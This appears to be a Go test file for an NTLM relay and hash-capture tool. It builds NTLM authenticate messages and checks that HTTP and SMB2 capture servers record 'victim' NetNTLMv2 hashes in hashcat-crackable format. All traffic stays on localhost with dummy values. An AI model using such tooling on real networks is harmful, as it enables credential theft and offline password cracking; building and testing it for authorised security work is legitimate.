package relay

import (
	"bufio"
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"io"
	"net"
	"net/http"
	"strings"
	"testing"
	"time"
)

// buildType3 assembles a structurally complete NTLM AUTHENTICATE (Type-3) so the
// capture-only parser can be exercised: it carries an LM response, an
// NtChallengeResponse of NTProofStr(16)+blob, and Unicode user/domain/workstation
// strings at the canonical field offsets.
func buildType3(t *testing.T, user, domain, ws string, proof [16]byte, blob []byte) []byte {
	t.Helper()
	u := encodeUTF16LE(user)
	d := encodeUTF16LE(domain)
	w := encodeUTF16LE(ws)
	lm := make([]byte, 24) // opaque dummy LM response
	nt := append(append([]byte(nil), proof[:]...), blob...)

	const hdr = 64
	lmOff := hdr
	ntOff := lmOff + len(lm)
	dOff := ntOff + len(nt)
	uOff := dOff + len(d)
	wOff := uOff + len(u)

	b := make([]byte, hdr)
	copy(b, ntlmSignature)
	binary.LittleEndian.PutUint32(b[8:12], MsgAuthenticate)
	put := func(off, l, o int) {
		binary.LittleEndian.PutUint16(b[off:off+2], uint16(l))
		binary.LittleEndian.PutUint16(b[off+2:off+4], uint16(l))
		binary.LittleEndian.PutUint32(b[off+4:off+8], uint32(o))
	}
	put(12, len(lm), lmOff)
	put(20, len(nt), ntOff)
	put(28, len(d), dOff)
	put(36, len(u), uOff)
	put(44, len(w), wOff)
	put(52, 0, 0)
	binary.LittleEndian.PutUint32(b[60:64], ntlmFlagUnicode)

	b = append(b, lm...)
	b = append(b, nt...)
	b = append(b, d...)
	b = append(b, u...)
	b = append(b, w...)
	return b
}

func TestHashcatLineFormat(t *testing.T) {
	proof := bytes.Repeat([]byte{0xAB}, 16)
	h := NetNTLMv2{
		User:       "alice",
		Domain:     "CORP",
		Challenge:  [8]byte{0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88},
		NTProofStr: proof,
		Blob:       []byte{0x01, 0x02},
	}
	got := h.HashcatLine()
	want := "alice::CORP:1122334455667788:" + strings.Repeat("AB", 16) + ":0102"
	if got != want {
		t.Fatalf("HashcatLine =\n  %s\nwant\n  %s", got, want)
	}
}

func TestBuildChallengeRoundTrip(t *testing.T) {
	challenge := [8]byte{0xDE, 0xAD, 0xBE, 0xEF, 0x01, 0x02, 0x03, 0x04}
	type2 := BuildChallenge(challenge, "WORKGROUP", "CORP", "WIN-RD", time.Unix(1_700_000_000, 0))

	if mt, err := MessageType(type2); err != nil || mt != MsgChallenge {
		t.Fatalf("BuildChallenge produced type %d (err %v), want challenge", mt, err)
	}
	c, err := ServerChallenge(type2)
	if err != nil {
		t.Fatalf("ServerChallenge: %v", err)
	}
	if c != challenge {
		t.Fatalf("challenge round-trip = %x, want %x", c, challenge)
	}

	flags := binary.LittleEndian.Uint32(type2[20:24])
	for _, want := range []uint32{ntlmFlagUnicode, ntlmFlagNTLM, ntlmFlagTargetInfo, ntlmFlagExtSessionSec} {
		if flags&want == 0 {
			t.Fatalf("challenge flags %#x missing %#x", flags, want)
		}
	}

	name, err := ntlmStringField(type2, 12, true)
	if err != nil {
		t.Fatalf("decode target name: %v", err)
	}
	if name != "WORKGROUP" {
		t.Fatalf("target name = %q, want WORKGROUP", name)
	}

	ti, err := ntlmField(type2, 40)
	if err != nil {
		t.Fatalf("target info field: %v", err)
	}
	if len(ti) == 0 {
		t.Fatal("empty TargetInfo (v2 clients need AV pairs)")
	}
	// The AV_PAIR list must end with AV_EOL.
	if got := binary.LittleEndian.Uint16(ti[len(ti)-4 : len(ti)-2]); got != avEOL {
		t.Fatalf("TargetInfo does not end with AV_EOL (got %#x)", got)
	}
	// And it must carry a timestamp (AV id 0x0007).
	if !bytes.Contains(ti, []byte{0x07, 0x00, 0x08, 0x00}) {
		t.Fatal("TargetInfo missing AV_TIMESTAMP")
	}
}

func TestParseAuthenticate(t *testing.T) {
	proof := bytes.Repeat([]byte{0x5A}, 16)
	blob := []byte{0x01, 0x01, 0x00, 0x00, 0xde, 0xad}
	type3 := buildType3(t, "svc_backup", "CORP", "WS01", [16]byte(proof), blob)

	f, err := ParseAuthenticate(type3)
	if err != nil {
		t.Fatalf("ParseAuthenticate: %v", err)
	}
	if f.User != "svc_backup" || f.Domain != "CORP" || f.Workstation != "WS01" {
		t.Fatalf("fields = %q\\%q @ %q", f.Domain, f.User, f.Workstation)
	}
	if !bytes.Equal(f.NTProofStr, proof) {
		t.Fatalf("NTProofStr = %x, want %x", f.NTProofStr, proof)
	}
	if !bytes.Equal(f.Blob, blob) {
		t.Fatalf("Blob = %x, want %x", f.Blob, blob)
	}
}

func TestParseAuthenticateRejectsBadInput(t *testing.T) {
	if _, err := ParseAuthenticate(make([]byte, 12)); err == nil {
		t.Fatal("accepted a 12-byte message")
	}
	if _, err := ParseAuthenticate(buildNTLM(MsgNegotiate, nil)); err == nil {
		t.Fatal("accepted a Type-1 as an authenticate")
	}
	// A Type-3 whose NtChallengeResponse is only 8 bytes is not v2.
	short := buildType3(t, "u", "d", "w", [16]byte{}, nil)
	// Overwrite the NtChallengeResponse length to 8.
	binary.LittleEndian.PutUint16(short[20:22], 8)
	if _, err := ParseAuthenticate(short); err == nil {
		t.Fatal("accepted a sub-16-byte NtChallengeResponse")
	}
}

func TestLedgerDedupAndExport(t *testing.T) {
	l := NewLedger()
	h := NetNTLMv2{
		User:       "u",
		Domain:     "d",
		Challenge:  [8]byte{1, 2, 3, 4, 5, 6, 7, 8},
		NTProofStr: bytes.Repeat([]byte{0x11}, 16),
		Blob:       []byte{0x22},
	}
	if !l.Add(h) {
		t.Fatal("first Add reported duplicate")
	}
	if l.Add(h) {
		t.Fatal("identical capture was not de-duplicated")
	}
	h2 := h
	h2.Challenge = [8]byte{8, 7, 6, 5, 4, 3, 2, 1}
	if !l.Add(h2) {
		t.Fatal("distinct capture rejected")
	}
	if l.Count() != 2 {
		t.Fatalf("Count = %d, want 2", l.Count())
	}
	out := l.Export()
	if strings.Count(out, "\n") != 2 {
		t.Fatalf("Export has %d lines, want 2:\n%s", strings.Count(out, "\n"), out)
	}
	if !strings.HasPrefix(l.ExportDocumented(), "#") {
		t.Fatal("documented export lacks the hashcat header")
	}
	if NewLedger().Export() != "" || NewLedger().ExportDocumented() != "" {
		t.Fatal("empty ledger must export nothing")
	}
}

func TestSinkholeHijackerRefused(t *testing.T) {
	led := NewLedger()
	tgt, err := SinkholeFactory(led, "http", nil)()
	if err != nil {
		t.Fatalf("factory: %v", err)
	}
	if _, err := tgt.Hijacker(); err == nil {
		t.Fatal("capture-only sinkhole exposed a hijacker")
	}
	// A well-formed Type-1 gets a challenge; an AUTHENTICATE records a hash.
	if _, err := tgt.Negotiate(buildNTLM(MsgNegotiate, nil)); err != nil {
		t.Fatalf("Negotiate: %v", err)
	}
	type3 := buildType3(t, "a", "b", "c", [16]byte(bytes.Repeat([]byte{9}, 16)), []byte{0x01})
	if err := tgt.Authenticate(type3); err != nil {
		t.Fatalf("Authenticate: %v", err)
	}
	if led.Count() != 1 {
		t.Fatalf("ledger count = %d, want 1", led.Count())
	}
}

// victimSendType3 drives the HTTP prompt → Type-1 → Type-3 handshake against a
// capture front-end using a caller-supplied Type-3, returning the final status.
func victimSendType3(t *testing.T, captureAddr string, type3 []byte) int {
	t.Helper()
	conn, err := net.DialTimeout("tcp", captureAddr, 5*time.Second)
	if err != nil {
		t.Fatalf("victim dial: %v", err)
	}
	defer conn.Close()
	br := bufio.NewReader(conn)

	send := func(token []byte) *http.Response {
		req, _ := http.NewRequest(http.MethodGet, "http://capture.local/", nil)
		req.Header.Set("Authorization", "NTLM "+base64.StdEncoding.EncodeToString(token))
		req.Header.Set("Connection", "keep-alive")
		if err := req.Write(conn); err != nil {
			t.Fatalf("victim write: %v", err)
		}
		resp, err := http.ReadResponse(br, req)
		if err != nil {
			t.Fatalf("victim read: %v", err)
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		return resp
	}

	if resp1 := send(buildNTLM(MsgNegotiate, nil)); resp1.StatusCode != http.StatusUnauthorized {
		t.Fatalf("victim Type-1: got %d, want 401", resp1.StatusCode)
	}
	return send(type3).StatusCode
}

// TestCaptureOnlyHTTPEndToEnd stands up the REAL HTTP capture front-end in
// capture-only mode (SinkholeFactory + discardSink, no target) and proves a victim
// handshake lands a crackable NetNTLMv2 in the ledger.
func TestCaptureOnlyHTTPEndToEnd(t *testing.T) {
	led := NewLedger()
	srv := NewCaptureServer(SinkholeFactory(led, "http", nil), discardSink{}, nil)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen: %v", err)
	}
	defer srv.Close()
	go srv.Serve(ln)

	type3 := buildType3(t, "alice", "CORP", "WS01",
		[16]byte(bytes.Repeat([]byte{0x77}, 16)), []byte{0x01, 0x01, 0x00, 0x00})
	if code := victimSendType3(t, ln.Addr().String(), type3); code != 200 {
		t.Fatalf("capture-only final status = %d, want 200", code)
	}

	if led.Count() != 1 {
		t.Fatalf("ledger count = %d, want 1", led.Count())
	}
	h := led.List()[0]
	if h.User != "alice" || h.Domain != "CORP" {
		t.Fatalf("captured identity = %q\\%q", h.Domain, h.User)
	}
	if h.Source != "http" {
		t.Fatalf("source = %q, want http", h.Source)
	}
	if h.Victim == "" {
		t.Fatal("victim address not recorded despite the victimAware hook")
	}
	if !strings.HasPrefix(h.HashcatLine(), "alice::CORP:") {
		t.Fatalf("hash line = %s", h.HashcatLine())
	}
}

// TestCaptureOnlySMB2EndToEnd proves the SMB2 front-end works in capture-only mode
// too: a coerced SMB client's Type-3 is recorded, and no relay target exists.
func TestCaptureOnlySMB2EndToEnd(t *testing.T) {
	led := NewLedger()
	srv := NewSMB2CaptureServer(SinkholeFactory(led, "smb", nil), discardSink{}, nil)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen: %v", err)
	}
	defer srv.Close()
	go srv.Serve(ln)

	conn, err := net.Dial("tcp", ln.Addr().String())
	if err != nil {
		t.Fatalf("dial: %v", err)
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(5 * time.Second))

	if err := writeNetBIOS(conn, buildClientSMB2Header(smb2CmdNegotiate, 1, 0)); err != nil {
		t.Fatal(err)
	}
	if _, err := readNetBIOS(conn); err != nil {
		t.Fatalf("negotiate response: %v", err)
	}

	type1 := buildNTLM(MsgNegotiate, nil)
	if err := writeNetBIOS(conn, buildClientSessionSetup(2, 0, clientNegTokenInit(type1))); err != nil {
		t.Fatal(err)
	}
	ssResp, err := readNetBIOS(conn)
	if err != nil {
		t.Fatalf("session setup #1: %v", err)
	}
	if respStatus(ssResp) != statusMoreProcessing {
		t.Fatalf("session setup #1 status = %#x", respStatus(ssResp))
	}
	type2, err := spnegoExtractNTLM(respSecBuffer(t, ssResp))
	if err != nil {
		t.Fatalf("extract Type-2: %v", err)
	}
	if c, _ := ServerChallenge(type2); c == ([8]byte{}) {
		t.Fatal("capture-only SMB2 issued a zero challenge")
	}

	sessionID := binary.LittleEndian.Uint64(ssResp[40:48])
	type3 := buildType3(t, "smbuser", "CORP", "WS02",
		[16]byte(bytes.Repeat([]byte{0x33}, 16)), []byte{0x02})
	setup3 := buildClientSessionSetup(3, sessionID, spnegoNegTokenResp(spnegoAcceptIncomplete, false, type3))
	if err := writeNetBIOS(conn, setup3); err != nil {
		t.Fatal(err)
	}
	final, err := readNetBIOS(conn)
	if err != nil {
		t.Fatalf("session setup #2: %v", err)
	}
	if respStatus(final) != statusSuccess {
		t.Fatalf("session setup #2 status = %#x, want SUCCESS", respStatus(final))
	}

	if led.Count() != 1 {
		t.Fatalf("ledger count = %d, want 1", led.Count())
	}
	if h := led.List()[0]; h.User != "smbuser" || h.Source != "smb" {
		t.Fatalf("captured = %+v", h)
	}
}
